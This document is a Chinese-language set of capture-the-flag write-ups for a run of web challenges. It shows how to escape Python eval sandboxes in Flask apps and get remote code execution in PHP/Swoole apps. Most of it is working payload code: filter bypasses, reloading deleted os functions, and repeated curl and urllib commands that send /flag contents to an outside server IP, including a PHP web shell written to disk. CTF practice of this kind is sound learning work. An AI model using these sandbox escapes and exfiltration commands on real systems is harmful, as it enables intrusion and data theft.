## 437
```
if '\\u' in code: return 'hacker?'
```
代表unicode编码，py中可以识别这个
- 在字符串里，`\u` 后面跟着 4 位十六进制数字，用来表示一个 Unicode 字符的编码
- 比如 `\u4f60` 表示汉字 “你”，`\u597d` 表示汉字 “好”
- 这种写法在很多编程语言和数据格式（如 JSON）中都用来表达非 ASCII 字符
## 438
```
?code=str(exec(')"`galf/ tac`=p?php.1/20244:011.821.512.06//:sptth k- lruc"(metsys.so ;so tropmi'[::-1]))
```
使用上一道题目的方法可以直接获取到flag
```
?code=str(exec(')"`yp.ppa 0 w- 46esab`=p?php.1/20244:011.821.512.06//:sptth k- lruc"(metsys.so ;so tropmi'[::-1]))
```
这个可以直接看到源代码
```python
from flask import Flask
from flask import request
import re


app = Flask(__name__)

def Q2B(uchar):
    inside_code = ord(uchar)
    if inside_code == 0x3000:
        inside_code = 0x0020
    else:
        inside_code -= 0xfee0
    if inside_code < 0x0020 or inside_code > 0x7e: 
        return uchar
    return chr(inside_code)

def stringQ2B(ustring):
    return "".join([Q2B(uchar) for uchar in ustring])

@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	code = stringQ2B(code)
    	if '\\u' in code:
    		return 'hacker?'
    	reg = re.compile(r'os|open|system|read|eval|builtins|curl|_|getattr|{')
    	if reg.search(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)

```
这个里面过滤了{，但是我们根本就用不到这个符号，所以其实相当于什么也没有过滤
## 439
```
?code=str(exec(')"`galf/ tac`=p?php.1/20244:011.821.512.06//:sptth k- lruc"(metsys.so ;so tropmi'[::-1]))
```
上面一道题目的payload依旧是能用的
```python
from flask import Flask
from flask import request
import re


app = Flask(__name__)

def Q2B(uchar):
    inside_code = ord(uchar)
    if inside_code == 0x3000:
        inside_code = 0x0020
    else:
        inside_code -= 0xfee0
    if inside_code < 0x0020 or inside_code > 0x7e: 
        return uchar
    return chr(inside_code)

def stringQ2B(ustring):
    return "".join([Q2B(uchar) for uchar in ustring])

@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	code = stringQ2B(code)
    	if '\\u' in code:
    		return 'hacker?'
    	if '\\x' in code:
    		return 'hacker?'
    	reg = re.compile(r'os|open|system|read|eval|builtins|curl|_|getattr|{')
    	if reg.search(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
ban掉了`\\x`
`\x` 是一种**转义序列**，用来表示十六进制形式的字符
## 440
这道题目把'禁用了
所以需要通过一个个ord和+拼接起来
ord是转换成ascii编码，chr是转换回来
可以用一个程序更换
```python
s = "import os;os.system('curl http://你的vps地址:端口?p=`ls`')"
res = ''
for i in s:
    res += f"chr({ord(i)})%2B"
print('str(exec('+res[:-3]+'))')
```
`base64 -w 0 app.py`是输出app.py的命令
```python
from flask import Flask
from flask import request
import re


app = Flask(__name__)

def Q2B(uchar):
    inside_code = ord(uchar)
    if inside_code == 0x3000:
        inside_code = 0x0020
    else:
        inside_code -= 0xfee0
    if inside_code < 0x0020 or inside_code > 0x7e: 
        return uchar
    return chr(inside_code)

def stringQ2B(ustring):
    return "".join([Q2B(uchar) for uchar in ustring])

@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	code = stringQ2B(code)
    	if '\\u' in code:
    		return 'hacker?'
    	if '\\x' in code:
    		return 'hacker?'
    	reg = re.compile(r'os|open|system|read|eval|builtins|curl|_|getattr|{|\'|"')
    	if reg.search(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
再次检查原代码，发现是禁用掉了引号
## 441
这一道题目是禁用掉了加号，说明之前的ord拼接的方式不可行
那么就换一种方法，使用join拼接
join是str的方法，可以使用`join['1','2','3']`这种方法拼接
```python
for i in s:

    res += f"chr({ord(i)}),"

print('exec(str().join(['+res[:-1]+']))')
```
直接exec执行就可以了，外部的str不是不需要加，如果加上就能让前端的界面打开
查看源代码
```python
from flask import Flask
from flask import request
import re


app = Flask(__name__)

def Q2B(uchar):
    inside_code = ord(uchar)
    if inside_code == 0x3000:
        inside_code = 0x0020
    else:
        inside_code -= 0xfee0
    if inside_code < 0x0020 or inside_code > 0x7e: 
        return uchar
    return chr(inside_code)

def stringQ2B(ustring):
    return "".join([Q2B(uchar) for uchar in ustring])

@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	code = stringQ2B(code)
    	if '\\u' in code:
    		return 'hacker?'
    	if '\\x' in code:
    		return 'hacker?'
    	reg = re.compile(r'os|open|system|read|eval|builtins|curl|_|getattr|{|\'|"|\+')
    	if reg.search(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
## 442
过滤了数字
```
?code=str(exec(request.args.get(request.method)))&GET=import os;os.system('curl -k https://60.215.128.110:44202/1.php?p=`cat /flag`')
```
有点恶心，但是可以直接通过request.args.get(request.method)绕过
因为这个程序里面不能出现任何的'和"，所以只能找一个字符串
request.method因为是get传参，所以返回值是GET
直接通过这个get就能获取
查看源代码
```python
from flask import Flask
from flask import request
import re


app = Flask(__name__)

def Q2B(uchar):
    inside_code = ord(uchar)
    if inside_code == 0x3000:
        inside_code = 0x0020
    else:
        inside_code -= 0xfee0
    if inside_code < 0x0020 or inside_code > 0x7e: 
        return uchar
    return chr(inside_code)

def stringQ2B(ustring):
    return "".join([Q2B(uchar) for uchar in ustring])

@app.route('/')
def app_index():
    code = request.args.get('code')
    if code:
    	code = stringQ2B(code)
    	if '\\u' in code:
    		return 'hacker?'
    	if '\\x' in code:
    		return 'hacker?'
    	reg = re.compile(r'os|open|system|read|eval|builtins|curl|_|getattr|{|\'|"|\+|[0-9]')
    	if reg.search(code)==None:
    		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
这个数字过滤有点太恶心了
## 443
现在两眼一抹黑
先打印出来已经有的东西出来看一下
```
code=str(globals())
```
输出下面的字符串
```
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <_frozen_importlib_external.SourceFileLoader object at 0x7f137d898b80>, '__spec__': None, '__annotations__': {}, '__builtins__': , '__file__': '/app/app.py', '__cached__': None, 'Flask': , 'request': , 're': , 'app': , 'Q2B': , 'stringQ2B': , 'app_index': }
```
这一道题目直接禁用了request这个输出
没有办法搞到输出怎么办，通过这个globals直接一个个拿
这个request是第10个，所以需要`list(globals().keys())[10]`来获取这个request
至于10不能拿到的问题，用True拼接
```
True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)

list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]
```
这个的结果是request这个字符串，需要`globals()[]`来获取这个对象
```
globals()[list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]]
```
这个等价于request
所以把上面一道题目的payload先转换成post
```
code=str(exec(request.args.get(request.method)))&POST=import os;os.system('curl -k https://60.215.128.110:44202/1.php?p=`cat /flag`')
```
再转换一遍
```
POST传入：
code=str(exec(globals()[list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]].args.get(globals()[list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]].method)))
GET传入：
POST=import os;os.system('curl -k https://60.215.128.110:44202/1.php?p=`cat /flag`')
```
注意一下不能写错true个数
源代码
```python
from flask import Flask
from flask import request
import re


app = Flask(__name__)

def Q2B(uchar):
    inside_code = ord(uchar)
    if inside_code == 0x3000:
        inside_code = 0x0020
    else:
        inside_code -= 0xfee0
    if inside_code < 0x0020 or inside_code > 0x7e: 
        return uchar
    return chr(inside_code)

def stringQ2B(ustring):
    return "".join([Q2B(uchar) for uchar in ustring])

@app.route('/',methods=['POST', 'GET'])
def app_index():
    if request.method == 'POST':
        code = request.form['code']
        if code:
        	code = stringQ2B(code)
        	if '\\u' in code:
        		return 'hacker?'
        	if '\\x' in code:
        		return 'hacker?'
        	reg = re.compile(r'os|open|system|read|eval|builtins|curl|_|getattr|{|\'|"|\+|[0-9]|request')
        	if reg.search(code)==None:
        		return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
## 444
直接给了你一个py文件，打开看一下写的是什么
```python
from flask import Flask
from flask import request
import re
app = Flask(__name__)
def Q2B(uchar):
    inside_code = ord(uchar)
    if inside_code == 0x3000:
        inside_code = 0x0020
    else:
        inside_code -= 0xfee0
    if inside_code < 0x0020 or inside_code > 0x7e:
        return uchar
    return chr(inside_code)

def stringQ2B(ustring):
    return "".join([Q2B(uchar) for uchar in ustring])

@app.route('/',methods=['POST', 'GET'])

def app_index():
    if request.method == 'POST':
        code = request.form['code']
        if code:
            code = stringQ2B(code)
            if '\\u' in code:
                return 'hacker?'
            if '\\x' in code:
                return 'hacker?'
            reg = re.compile(r'os|open|system|read|eval|builtins|curl|_|getattr|{|\'|"|\+|[0-9]|request|len')
            if reg.search(code)==None:
                return eval(code)
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=80)
```
先打开网页，查看一下能用什么
先输入
```
code=str(globals())
```
输出：
```
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <_frozen_importlib_external.SourceFileLoader object at 0x7f1624dceb80>, '__spec__': None, '__annotations__': {}, '__builtins__': , '__file__': '/app/app.py', '__cached__': None, 'Flask': , 'request': , 're': , 'app': , 'Q2B': , 'stringQ2B': , 'app_index': }
```
和之前一样，通过`list(globals().keys())[10]`拿到第十个需要过滤的字符串，然后过滤
感觉可以-6，尝试一下
```
list(globals().keys())[-True-True-True-True-True-True]
```
能工作
先掏出我们的祖传payload
```
POST
code=str(exec(request.args.get(request.method)))

GET
POST=import os;os.system('curl -k https://60.215.128.110:44202/1.php?p=`cat /flag`')
```
把request更换成`list(globals().keys())[-True-Ture-True-True-Ture-True]`
不对，过滤了os
但是我们是放在GET里的，应该不重要
经过检查发现这个payload是错误的，因为这个只能输出一个request字符串，而不是globals里面的这个request对象，所以我们应该写成
```
globals()[list(globals().keys())[-True-True-True-True-True-True]]
```
那么最终payload
```
POST
code=str(exec(globals()[list(globals().keys())[-True-True-True-True-True-True]].args.get(globals()[list(globals().keys())[-True-True-True-True-True-True]].method)))

GET
?POST=import os;os.system('curl -k https://60.215.128.110:44202/1.php?p=`cat /flag`')
```
## 445
查看下载的源代码，删除了两个属性
```python
del os.system
del os.popen
```
所以我们代码执行还是能按照刚才的方式执行代码，但是触发就需要另外找条件触发、
但是我们都直接拿到了执行的权限，为什么不重新把这两个加载进来呢
简单介绍一下reload，reload 是 Python 中用于重新加载已导入模块的函数。
作用
- Python 的模块在导入时会被缓存，后续再次导入同一模块时不会重新执行模块代码，而是直接使用缓存
- reload 函数可以让已经导入的模块重新执行代码，更新模块内容（相当于“刷新”模块），适合在开发或调试时修改代码后即时生效，而不需要重启程序
使用方
- Python 2 中 reload() 是内置函数，可以直接调用
- Python 3 中，reload() 被移到 importlib 模块中，需要先导入使用
```python
from importlib import reload;
reload(os);
```
直接用是不对的，因为request的位置被放到了倒数第七个
所以把上面一道题目的payload的-True增加一个就行了
```
POST:
code=str(exec(globals()[list(globals().keys())[-True-True-True-True-True-True-True]].args.get(globals()[list(globals().keys())[-True-True-True-True-True-True-True]].method)))

GET:
?POST=from importlib import reload;reload(os);os.system('curl -k https://60.215.128.110:44202/1.php?p=`cat /flag`')
```
## 446
```python
del os.system
del os.popen
del imp.reload
```
你过滤了吗？你没有完全过滤
`imp` 是 Python 早期用于动态加载模块的内置模块，在 Python 3.4 之后，`imp` 模块已被废弃，不再推荐使用，而是被更强大的 `importlib` 模块所取代
直接用上面一道题的payload，但是发现不行
request的位置又被换了，那就重新找，倒数第九个
我的评价是可以用正着数了
```
POST:
code=str(exec(globals()[list(globals().keys())[-True-True-True-True-True-True-True-True-True]].args.get(globals()[list(globals().keys())[-True-True-True-True-True-True-True-True-True]].method)))

GET:
?POST=from importlib import reload;reload(os);os.system('curl -k https://60.215.128.110:44202/1.php?p=`cat /flag`')
```
## 447
```python
import re
import os
import imp
del os.system
del os.popen
del imp.reload
import subprocess
del subprocess.Popen
del subprocess.call
del subprocess.run
del subprocess.getstatusoutput
del subprocess.getoutput
del subprocess.check_call
del subprocess.check_output
import timeit
del timeit.timeit
```
增加了这些东西，但是没有卵用
我换成正数了，倒数有点难受
注意一下正数时后的个数就行，最好str看一下确定一下
```
POST:
code=str(exec(globals()[list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]].args.get(globals()[list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]].method)))

GET:
?POST=from importlib import reload;reload(os);os.system('curl -k https://60.215.128.110:44202/1.php?p=`cat /flag`')
```
## 448
```python
import os
import imp
del os.system
del os.popen
del imp.reload
import subprocess
del subprocess.Popen
del subprocess.call
del subprocess.run
del subprocess.getstatusoutput
del subprocess.getoutput
del subprocess.check_call
del subprocess.check_output
import timeit
del timeit.timeit
```
这一段换成了下面这一段
```python
import sys 
sys.modules['os']=None
sys.modules['imp']=None
sys.modules['subprocess']=None
sys.modules['socket']=None
sys.modules['timeit']=None
sys.modules['platform']=None
```
题把好多模块都设置为None，sys.modules 是一个字典，记录了所有已加载的模块。键为模块名，值为模块对象
将 sys.modules[‘模块名’] 设为 None，可以让 Python 认为该模块已被加载，但实际值为 None。这会导致后续 import 该模块时，不再真正加载，而是返回 None（或者报错）
可以通过shutil这个库的复制文件功能把os.py文件复制一份，然后重新引用应该就行
但是这一道题目的库文件的位置应该是默认的，不然不能从其他的方法知道
GET传入
```
?POST=import shutil;shutil.copy('/usr/local/lib/python3.8/os.py','a.py');import a;a.system('curl -k https://60.215.128.110:44202/1.php?p=`cat /flag`')
```
这道题目里面依赖的库没有变化，所以request还是正常获取
POST传入
```
code=str(exec(globals()[list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]].args.get(globals()[list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]].method)))
```
## 449
```python
import sys 
sys.modules['os']=None
sys.modules['imp']=None
sys.modules['subprocess']=None
sys.modules['socket']=None
sys.modules['timeit']=None
sys.modules['platform']=None
sys.modules['sys']=None

app = Flask(__name__)
sys.modules['importlib']=None
del sys
```
他把sys都删除掉了，然后又把reload给ban掉了，两头堵
直接使用a=open('/flag').read()进行读取
这个是python的内置函数，并不需要任何的引用
然后使用urllib来发送函数
- urllib.request：用于打开和读取 URL，发送 HTTP/HTTPS 请求，并获取响应内容
- urllib.error：包含 urllib.request 相关的异常处理，如请求失败时的错误
- urllib.parse：用于解析 URL，包括分解和构造 URL 的各个部分
- urllib.robotparser：解析和处理网站的 robots.txt 文件，判断哪些网页允许爬取
```
a=open('/flag').read();
from urllib.request import urlopen;
urlopen('http://你的vps地址:端口?p='%2Ba)
```
这个是题解给我的解法，需要用url编码把+编辑出来
但是我感觉其实{}包含也是可以的，尝试一下
```
code=str(exec(globals()[list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]].args.get(globals()[list(globals().keys())[True-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)-(-True)]].method)))
```
等会，flag出不来，问题在我的vps使用的是https协议，不能用http协议，所以需要更换一下urlopen的写法
```
?POST=a=open('/flag').read();import ssl;from urllib.request import urlopen;ctx=ssl._create_unverified_context();urlopen('https://60.215.128.110:44202/1.php?p='%2Ba,context=ctx)
```
成功了，甚至是有{}的
因为没有经过shell语言的过滤，所以是有{}的
这一段中的ctx相当于告诉python你不用在意这个证书，也不用校验对方的证书是否合法，直接用就行了
# 其他-另类RCE
## 450
```php
<?php
highlight_file(__FILE__);
$ctfshow=$_GET['ctfshow'];
if(preg_match('/^[a-z]+[\^][a-z]+[\^][a-z]+$/', $ctfshow)){
    eval("($ctfshow)();");
}
```
他要长得像`abc^abc^abc`
众所周知，一个字符异或他自己是0
一个字符异或0是他自己
所以直接`phpinfo^phpinfo^phpinfo`
## 451
```php
<?php  
highlight_file(__FILE__);  
$ctfshow=$_GET['ctfshow'];  
if(preg_match('/^[a-z]+[\^][a-z]+[\^][a-z]+$/', $ctfshow)){  
    if(!preg_match('/phpinfo/', $ctfshow)){  
        eval("($ctfshow)();");  
    }  
}
```
不能出现phpinfo，但是要求全是字母，还有两个^
那没办法了，只能自己构建一个了
根据刚才的算法，只要把phpinfo平均分到各个字符串里就行了
```
ahpinfo^ahpibfo^phpibfo
``` 
## 452
```php
<?php    
highlight_file(__FILE__);  
$ctfshow=$_GET['ctfshow'];    
if(!preg_match('/\'|\"|[0-9]|\{|\[|\~|\^|phpinfo|\$/i', $ctfshow)){  
    eval($ctfshow);  
}
```
不能出现数字，不能出现异或，不能出现取反，但是没有过滤直接执行代码
不能用'和"，那就用\`
这个是一个在php.ini里面的配置
更改了这个配置就行
## 453
```
/ctf/show?s=XXX file_get_contents($_POST['s'])
```
注释里面写的这个有点诡异
get传入/ctf/show?s=XXX，POST传入文件
先写一个index.php查看源文件内容防止瞎猜
```php
<?php

$http = new Swoole\Http\Server('0.0.0.0', 80);

$http->on('start', function ($server) {
    echo "Swoole http server is started at http://0.0.0.0:80\n";
});

$http->on('request', function ($request, $response) {
    list($controller, $action) = explode('/', trim($request->server['request_uri'], '/'));
    $route = array('ctf');
    $method = array('show','file','exec');
    if(in_array($controller, $route) && in_array($action, $method)){
    	(new $controller)->$action($request, $response);
    }else{
    	 $response->end('<h3>where is flag?</h3><!--/ctf/show?s=XXX  file_get_contents($_POST[\'s\'])-->');
    }
    
});
$http->start();

class ctf{
	public function show($request,$response){
		 $response->header('Content-Type', 'text/html; charset=utf-8');
		 $s=$request->post['s'];
		 if(isset($s)){
		 	$response->end(file_get_contents($s));
		 }else{
		 	$response->end('s not found');
		 }
	}
	public function file($request,$response){
 		 $response->header('Content-Type', 'text/html; charset=utf-8');
		 $s=$request->post['s'];
		 if(isset($s)){
		 	file_put_contents('shell.php', $s);
		 	$response->end('file write done in /var/www/shell.php');
		 }else{
		 	$response->end('s not found');
		 }
	}
	public function exec($request,$response){
		system('php shell.php');
		$response->end('command exec done');
	}
}

```
也就是我们访问路径`/ctf/file`，然后POST传入内容，就会被写进`shell.php`。接着再访问路径`/ctf/exec`就可以执行`shell.php`的代码

同样的，我们用curl外带执行系统命令即可
再传出的时候可能遇到显示只能显示第一行，如果换行的话不会显示，这种情况下通过 | base64进行base64编码然后输出，这样子输出一定是一行的
最终的payload长这个样子：
```php
<?php system('curl -k https://60.215.128.110:44202/1.php?p=`cat f* | base64 `');?>
```
## 454
```php

<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2021-02-04 22:43:04
# @Last Modified by:   h1xa
# @Last Modified time: 2021-02-05 03:36:52
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/


$http = new Swoole\Http\Server('0.0.0.0', 80);

$http->on('start', function ($server) {
    echo "Swoole http server is started at http://0.0.0.0:80\n";
});

$http->on('request', function ($request, $response) {
    list($controller, $action) = explode('/', trim($request->server['request_uri'], '/'));
    $route = array('ctf');
    $method = array('show','file','include');
    if(in_array($controller, $route) && in_array($action, $method)){
    	(new $controller)->$action($request, $response);
    }else{
    	 $response->end('<h3>where is flag?</h3><!--/ctf/show?s=XXX  file_get_contents($_POST[\'s\'])-->');
    }
    
});
$http->start();

class ctf{
	public function show($request,$response){
		 $response->header('Content-Type', 'text/html; charset=utf-8');
		 $s=$request->post['s'];
		 if(isset($s)){
		 	$response->end(file_get_contents($s));
		 }else{
		 	$response->end('s not found');
		 }
	}
	public function file($request,$response){
 		 $response->header('Content-Type', 'text/html; charset=utf-8');
		 $s=$request->post['s'];
		 if(isset($s)){
		 	file_put_contents('shell.php', $s);
		 	$response->end('file write done in /var/www/shell.php');
		 }else{
		 	$response->end('s not found');
		 }
	}
	public function include($request,$response){
		include('shell.php');
		$response->end('include done');
	}
}
```
和上面一道题目没有什么区别，唯一的区别是把触发的方法从exec文件夹换成了include文件夹
GET：
```
ctf/file
```
POST：
```
s=<?php system('curl -k https://60.215.128.110:44202/1.php?p=`cat f* | base64 `');?>
```

然后GET:
```
ctf/include
```
## 455
```php
public function reload($request,$response){
		global $http;
		$http->reload();
		$response->end('reload done');
	}
```
多了一个reload函数，但是并没有什么实际用处

## 456
更改了end的输出，当作没有

## 457
```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2021-02-06 01:58:32
# @Last Modified by:   h1xa
# @Last Modified time: 2021-02-06 12:19:36
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

highlight_file(__FILE__);
error_reporting(0);
include('flag.php');
abstract class user{
    public  $username;
    public  $password;
    function __construct($u,$p){
        $this->username=$u;
        $this->password=$p;
    }
    abstract  public  function check();
}

class visitor extends user{
    public  function check(){
        return ($this->username!=='admin' && $this->password!=='admin888');
    }
}

class admin extends user{
    public  function check(){
        $u= call_user_func($this->password);
        return $u=='admin';
    }
}


$u=$_GET['u'];
$p=$_GET['p'];

if(isset($u)&&isset($p)){
    if((new visitor($u,$p))->check()){
        die('welcome visitor :'.$u);
    }
    if((new admin($u,$p))->check()){
        die('welcome admin :'.$u.' flag is :'.$flag);
    }
}
```
这里对比的是"admin"和你的函数运行的值
这里因为用的是松散比较，所以只需要执行一个能返回布尔值为true的就行
但是其实找一个返回整型为0的也行
## 458
这道题目换成了强比较，要求返回的值一定是admin
这里我们可以通过直接获取class的名字来进行强比较
这里也是恰好，class的名字就是admin
## 459
```php
<?php  
  
/*  
# -*- coding: utf-8 -*-  
# @Author: h1xa  
# @Date:   2021-02-06 01:58:32  
# @Last Modified by:   h1xa  
# @Last Modified time: 2021-02-06 13:25:16  
# @email: h1xa@ctfer.com  
# @link: https://ctfer.com  
  
*/  
  
highlight_file(__FILE__);  
error_reporting(0);  
include('flag.php');  
  
  
$u=$_GET['u'];  
$p=$_GET['p'];  
  
if(isset($u)&&isset($p)){    copy($u, $p.'.php');  
}
```
因为要在新的文件里显示，所以需要写成另一种编码的形式，不然明文是看不见php的flag的
但是这个u可以写成`php://filter/read=convert.base64-encode/resource=flag.php`的形式，使用伪协议可以写进去
最后直接复制到另一个文件，然后打开另一个文件直接看就行
## 460
```python
from flask import Flask
from flask import request
import re
import sys 
from func_timeout import func_set_timeout
import time
import func_timeout
import random

sys.modules['os']=None
sys.modules['imp']=None
sys.modules['subprocess']=None
sys.modules['socket']=None
sys.modules['timeit']=None
sys.modules['platform']=None
sys.modules['sys']=None

app = Flask(__name__)
sys.modules['importlib']=None
del sys

@func_set_timeout(0.7)
def run(s):
    time.sleep(randmon.random())
    return eval(s)

def Q2B(uchar):
    inside_code = ord(uchar)
    if inside_code == 0x3000:
        inside_code = 0x0020
    else:
        inside_code -= 0xfee0
    if inside_code < 0x0020 or inside_code > 0x7e: 
        return uchar
    return chr(inside_code)

def stringQ2B(ustring):
    return "".join([Q2B(uchar) for uchar in ustring])


@app.route('/',methods=['POST', 'GET'])
def app_index():
    if request.method == 'POST':
        code = request.form['code']
        if code:
            code = stringQ2B(code)
            if '\\u' in code:
                return 'hacker?'
            if '\\x' in code:
                return 'hacker?'
            reg = re.compile(r'os|open|system|read|eval|builtins|curl|_|getattr|{|\'|"|\+|[0-9]|request|len')
            if reg.search(code)==None:
                try:
                    s=run(code)
                    return s
                except func_timeout.exceptions.FunctionTimedOut:
                    return exec('1')
    return 'where is flag?<!-- /?code -->'

if __name__=="__main__":
    app.run(host='0.0.0.0',port=8080)

```